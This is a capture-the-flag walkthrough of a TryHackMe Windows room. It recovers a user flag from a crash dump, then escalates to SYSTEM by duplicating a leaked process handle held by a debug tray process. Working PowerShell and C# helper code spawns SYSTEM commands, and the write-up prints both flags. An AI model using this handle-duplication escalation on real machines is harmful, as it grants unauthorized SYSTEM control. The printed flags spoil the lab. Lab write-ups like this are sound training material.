# SQ4: Hand-Me-Down

**Platform:** TryHackMe  
**Event:** Sidequests 2026 — Advent of Cyber 2026 sidequest  
**Difficulty:** Medium  
**Category:** Windows Reverse Engineering  
**Room:** [SQ4: Hand-Me-Down](https://tryhackme.com/)

> Beginner-friendly, copy-and-paste walkthrough based on the commands successfully used in the authorized TryHackMe lab. Follow the steps in order. The process IDs and handle values shown below are from my session; your values may be different.

## Overview

The challenge involves investigating the Timberline Device Health components on a Windows target. The attack path starts with a crash dump containing sensitive memory data, then moves through service configuration, a writable logs directory, debug-mode behavior, and an inherited process handle.

The debug tray process runs as the interactive user but holds a full-access process handle to the LocalSystem service process. We duplicate that handle into our PowerShell process and use it as the parent-process attribute when creating a new process. The new process runs as SYSTEM, which allows us to read the Administrator's flag.

## Challenge Details

| Property | Value |
|---|---|
| Challenge | SQ4: Hand-Me-Down |
| Platform | TryHackMe |
| Category | Windows Reverse Engineering |
| Target | `TBL-JUMP-01` |
| Target IP during this session | `10.48.153.96` |
| User account | `TBL-JUMP-01\testuser` |
| Main service | `TimberlineDHS` |
| Service account | `LocalSystem` |

## Part 1 — Get the User Flag

### Step 1. Find the crash dump

On the Windows target, the crash dump was located here:

```text
C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp
```

Copy this file from the Windows target to your Kali machine. In this session, the file was placed in:

```text
~/THM/SQ4/svchost.exe.4392.dmp
```

Make sure you run the next commands from the directory containing the dump.

### Step 2. Extract the user flag on Kali

Open a Kali terminal and move to the folder containing the dump:

```bash
cd ~/THM/SQ4
```

Search the dump for the Timberline licence-key marker:

```bash
strings -el svchost.exe.4392.dmp | grep -i -C 3 "TDHA_LICENCE_KEY"
```

The `-el` option tells `strings` to look for 16-bit little-endian (wide-character) strings. The `grep` command searches for the marker and displays nearby lines.

The user flag recovered in this session was:

```text
THM{cr4sh_dump5_n3v3r_f0rg3t}
```

<badge>USER FLAG RECOVERED</badge>

## Part 2 — Prepare the Windows Privilege Escalation

> The remaining steps are performed in the Windows RDP session as `TBL-JUMP-01\\testuser`. Use one PowerShell window and keep it open. The duplicated process handle is valid only inside the PowerShell process that created it. Do not close that window or restart the relevant service/tray process before completing the steps.

### Step 3. Confirm your current user and privileges

Open PowerShell and run:

```powershell
whoami
whoami /priv
```

The account in this session was:

```text
tbl-jump-01\testuser
```

SeDebugPrivilege was not enabled. We will use the process handle exposed by the debug tray instead.

### Step 4. Inspect the Timberline service

Run:

```powershell
sc.exe qc TimberlineDHS
```

The service runs as LocalSystem. In this session, its process ID was `2392`.

The associated tray executable is:

```text
C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe
```

### Step 5. Check the logs directory permissions

Run:

```powershell
icacls "C:\ProgramData\Timberline Systems\Device Health\logs"
```

The logs directory allows the Users group to write data. This is important because the application checks for a debug log file in this directory.

### Step 6. Create the debug trigger file

Run this in PowerShell:

```powershell
$log = "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log"
New-Item -Path $log -ItemType File
```

The Timberline tray application should relaunch in debug mode.

### Step 7. Find the debug tray process

In this session, the tray process was PID `1672`, and its command line included `/debug`. You can inspect it with:

```powershell
Get-CimInstance Win32_Process |
    Where-Object { $_.Name -eq "TimberlineHealthTray.exe" } |
    Select-Object ProcessId, ParentProcessId, ExecutablePath, CommandLine
```

Record the tray PID and its parent PID. In my session:

- Tray PID: `1672`
- Parent/service PID: `2392`

The tray process itself still ran as `testuser`. A SYSTEM parent PID does not automatically mean the tray process has a SYSTEM token.

### Step 8. Find the inherited process handle

Run Sysinternals Handle against the tray process. The tool was located in `C:\Tools\Sysinternals`:

```powershell
& "C:\Tools\Sysinternals\handle64.exe" -a -p 1672
```

Look for a Process handle pointing to the service process `svchost.exe(2392)`. The relevant line in this session was:

```text
2D4: Process       svchost.exe(2392)
```

The source handle value is `0x2D4`. If your tray PID or handle value differs, use the values from your own output in the commands below.

## Part 3 — Duplicate the SYSTEM Process Handle

### Step 9. Declare the Windows API functions

Run this complete block in the same PowerShell window:

```powershell
Add-Type @'
using System;
using System.Runtime.InteropServices;

public class HandleCheck {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
}
'@

Add-Type @'
using System;
using System.Runtime.InteropServices;

public class HandleDuplicate {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool DuplicateHandle(
        IntPtr hSourceProcessHandle,
        IntPtr hSourceHandle,
        IntPtr hTargetProcessHandle,
        out IntPtr lpTargetHandle,
        uint dwDesiredAccess,
        bool bInheritHandle,
        uint dwOptions
    );

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
}
'@

Add-Type @'
using System;
using System.Runtime.InteropServices;

public class ProcessHandleCheck2 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern uint GetProcessId(IntPtr process);
}
'@
```

### Step 10. Open the tray process and duplicate its SYSTEM handle

The following commands use the values observed in this session. If your tray PID or handle differs, replace `1672` and `0x2D4` with your own values.

```powershell
$tray = [HandleCheck]::OpenProcess(0x40, $false, 1672)

if ($tray -eq [IntPtr]::Zero) {
    throw "OpenProcess failed. Win32 error: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())"
}

$sourceHandle = [IntPtr]::new([long]0x2D4)
$duplicated = [IntPtr]::Zero

$result = [HandleDuplicate]::DuplicateHandle(
    $tray,
    $sourceHandle,
    [HandleDuplicate]::GetCurrentProcess(),
    [ref]$duplicated,
    0,
    $false,
    0x2
)

if (-not $result) {
    throw "DuplicateHandle failed. Win32 error: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())"
}

"Duplicated handle: $duplicated"
```

Check which process the duplicated handle points to:

```powershell
[ProcessHandleCheck2]::GetProcessId($duplicated)
```

Expected result in this session:

```text
2392
```

This confirms that the duplicated handle refers to the Timberline service process. Keep this PowerShell window open because `$duplicated` is needed for the next steps.

## Part 4 — Spawn a SYSTEM Process

### Step 11. Add the process-creation helper

This helper uses the Windows process attribute list APIs to set the parent process to the process referenced by our duplicated handle. Copy and run the entire block:

```powershell
Add-Type @'
using System;
using System.Text;
using System.Runtime.InteropServices;

public class SQ4SystemSpawn {
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars, dwFillAttribute;
        public int dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFOEX {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool InitializeProcThreadAttributeList(
        IntPtr list, int count, int flags, ref IntPtr size);

    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool UpdateProcThreadAttribute(
        IntPtr list, uint flags, IntPtr attribute,
        IntPtr value, IntPtr size, IntPtr previous, IntPtr returnSize);

    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    static extern bool CreateProcessW(
        string app, StringBuilder cmd, IntPtr procAttr, IntPtr threadAttr,
        bool inherit, uint flags, IntPtr environment, string directory,
        ref STARTUPINFOEX startup, out PROCESS_INFORMATION processInfo);

    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool DeleteProcThreadAttributeList(IntPtr list);

    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);

    public static int Run(IntPtr parent, string output) {
        IntPtr size = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);

        IntPtr list = Marshal.AllocHGlobal(size);
        IntPtr parentValue = Marshal.AllocHGlobal(IntPtr.Size);

        try {
            if (!InitializeProcThreadAttributeList(list, 1, 0, ref size))
                throw new Exception("Initialize failed: " + Marshal.GetLastWin32Error());

            Marshal.WriteIntPtr(parentValue, parent);

            if (!UpdateProcThreadAttribute(
                list, 0, new IntPtr(0x00020000),
                parentValue, new IntPtr(IntPtr.Size), IntPtr.Zero, IntPtr.Zero))
                throw new Exception("Attribute failed: " + Marshal.GetLastWin32Error());

            STARTUPINFOEX si = new STARTUPINFOEX();
            si.StartupInfo.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));
            si.lpAttributeList = list;

            PROCESS_INFORMATION pi;

            string command = "/c whoami > \"" + output + "\" 2>&1";
            StringBuilder cmd = new StringBuilder(
                "\"C:\\Windows\\System32\\cmd.exe\" " + command);

            if (!CreateProcessW(
                "C:\\Windows\\System32\\cmd.exe", cmd,
                IntPtr.Zero, IntPtr.Zero, false,
                0x00080000 | 0x08000000,
                IntPtr.Zero, "C:\\Windows\\System32",
                ref si, out pi))
                throw new Exception("CreateProcess failed: " + Marshal.GetLastWin32Error());

            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return pi.dwProcessId;
        }
        finally {
            DeleteProcThreadAttributeList(list);
            Marshal.FreeHGlobal(parentValue);
            Marshal.FreeHGlobal(list);
        }
    }
}
'@
```

### Step 12. Verify that the new process is SYSTEM

Run:

```powershell
$proof = "C:\Users\Public\sq4-system-proof.txt"
Remove-Item $proof -Force -ErrorAction SilentlyContinue

$child = [SQ4SystemSpawn]::Run($duplicated, $proof)

"Created child PID: $child"
Start-Sleep -Seconds 2
Get-Content $proof
```

The successful output in my session was:

```text
Created child PID: 3820
nt authority\system
```

Your PID will probably be different. The important part is the identity:

```text
nt authority\system
```

**Do not skip this verification.** A child process having a SYSTEM parent PID is not enough by itself. The `whoami` output confirms the token used by the newly created process.

## Part 5 — Get the Root Flag

### Step 13. Find the Administrator profile

Run:

```powershell
Get-ChildItem C:\Users -Force
```

The Administrator profile was present:

```text
C:\Users\Administrator
```

The current user cannot necessarily read the Administrator profile directly. We will run the directory listing through the SYSTEM process-creation helper.

### Step 14. List the Administrator Desktop as SYSTEM

Run:

```powershell
$proof = "C:\Users\Public\sq4-admin-desktop.txt"
$command = 'dir /a "C:\Users\Administrator\Desktop" > "' + $proof + '" 2>&1'

[SQ4SystemSpawn]::Run($duplicated, $proof)
```

**Important:** The helper above runs `whoami` and does not accept an arbitrary command. For the directory listing and root-flag read, use the command-capable helper in the next step instead.

### Step 15. Add a helper that runs a chosen command as SYSTEM

Copy and run this complete block:

```powershell
Add-Type @'
using System;
using System.Text;
using System.Runtime.InteropServices;

public class SQ4RootRead {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    public struct SI {
        public int cb;
        public string reserved, desktop, title;
        public int x,y,xsize,ysize,xcount,ycount,fill,flags;
        public short show,reserved2;
        public IntPtr reservedPtr,input,output,error;
    }

    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    public struct SIX {
        public SI StartupInfo;
        public IntPtr attributes;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PI {
        public IntPtr process, thread;
        public int pid, tid;
    }

    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool InitializeProcThreadAttributeList(IntPtr p,int n,int f,ref IntPtr s);

    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool UpdateProcThreadAttribute(IntPtr p,uint f,IntPtr a,IntPtr v,IntPtr s,IntPtr prev,IntPtr ret);

    [DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    static extern bool CreateProcessW(string app,StringBuilder cmd,IntPtr pa,IntPtr ta,bool inherit,uint flags,IntPtr env,string dir,ref SIX si,out PI pi);

    [DllImport("kernel32.dll")]
    static extern bool DeleteProcThreadAttributeList(IntPtr p);

    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);

    [DllImport("kernel32.dll")]
    static extern uint WaitForSingleObject(IntPtr h,uint ms);

    public static int Run(IntPtr parent,string command) {
        IntPtr size=IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero,1,0,ref size);
        IntPtr list=Marshal.AllocHGlobal(size);
        IntPtr pv=Marshal.AllocHGlobal(IntPtr.Size);
        try {
            if(!InitializeProcThreadAttributeList(list,1,0,ref size))
                throw new Exception("Init: "+Marshal.GetLastWin32Error());

            Marshal.WriteIntPtr(pv,parent);
            if(!UpdateProcThreadAttribute(list,0,new IntPtr(0x20000),pv,new IntPtr(IntPtr.Size),IntPtr.Zero,IntPtr.Zero))
                throw new Exception("Attribute: "+Marshal.GetLastWin32Error());

            SIX si=new SIX();
            si.StartupInfo.cb=Marshal.SizeOf(typeof(SIX));
            si.attributes=list;
            PI pi;

            StringBuilder cmd=new StringBuilder("\"C:\\Windows\\System32\\cmd.exe\" /c "+command);
            if(!CreateProcessW("C:\\Windows\\System32\\cmd.exe",cmd,IntPtr.Zero,IntPtr.Zero,false,0x00080000|0x08000000,IntPtr.Zero,"C:\\Windows\\System32",ref si,out pi))
                throw new Exception("CreateProcess: "+Marshal.GetLastWin32Error());

            WaitForSingleObject(pi.process,10000);
            CloseHandle(pi.thread);
            CloseHandle(pi.process);
            return pi.pid;
        }
        finally {
            DeleteProcThreadAttributeList(list);
            Marshal.FreeHGlobal(pv);
            Marshal.FreeHGlobal(list);
        }
    }
}
'@
```

### Step 16. List the Administrator Desktop and identify the flag filename

Run:

```powershell
$proof = "C:\Users\Public\sq4-admin-desktop.txt"
$command = 'dir /a "C:\Users\Administrator\Desktop" > "' + $proof + '" 2>&1'

[SQ4RootRead]::Run($duplicated, $command)
Start-Sleep -Seconds 2
Get-Content $proof
```

The listing in this session showed:

```text
C:\Users\Administrator\Desktop
flag.txt
```

Note that the filename is `flag.txt`, not `root.txt`.

### Step 17. Read the root flag

Run:

```powershell
$proof = "C:\Users\Public\sq4-root-flag.txt"
$command = 'type "C:\Users\Administrator\Desktop\flag.txt" > "' + $proof + '" 2>&1'

[SQ4RootRead]::Run($duplicated, $command)
Start-Sleep -Seconds 2
Get-Content $proof
```

The root flag recovered in this session was:

```text
THM{4_d00r_k3pt_0p3n_f0r_y}
```

<badge>ROOT FLAG RECOVERED</badge>

## Flags

| Flag | Value |
|---|---|
| User | `THM{cr4sh_dump5_n3v3r_f0rg3t}` |
| Root | `THM{4_d00r_k3pt_0p3n_f0r_y}` |

## Troubleshooting Notes

- **The crash dump command returns no output:** Confirm you are in the directory containing `svchost.exe.4392.dmp` and use the `-el` option for wide-character strings.
- **The debug tray PID differs:** Re-run the process query and use the current tray PID in the Handle command and `OpenProcess` call.
- **The handle value differs:** Use the hexadecimal handle shown by Handle for the tray process. Do not blindly reuse `0x2D4` on another run.
- **The duplicated handle does not resolve to the service PID:** Stop and re-check the source process and handle target before proceeding.
- **The proof file is inaccessible:** Use a path under `C:\Users\Public`, as in the examples, rather than `C:\Windows\Temp`.
- **The root file is not called `root.txt`:** List the Administrator Desktop and use the exact filename shown. In this room it was `flag.txt`.
- **The SYSTEM proof does not show `nt authority\\system`:** Do not assume escalation succeeded. Verify the handle target and process-creation output again.

## Key Lessons

- Crash dumps can contain sensitive information, including Unicode strings.
- Service configuration and directory ACLs can reveal a route to influence a privileged application.
- A debug-mode child process may still run under the interactive user's token.
- Process handles are capabilities; inspect their target and granted access.
- Duplicating an existing process handle can provide access that the current user's token does not directly have.
- The `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` technique used here allowed the spawned process to run with the SYSTEM token.
- Always verify the actual process identity with `whoami`.
- Check the real flag filename instead of assuming it is named `root.txt`.

## Completion

Both flags were successfully recovered, and the SYSTEM token of the spawned process was explicitly verified.

**SQ4: Hand-Me-Down — completed.**

---

*Write-up by LordKraken*
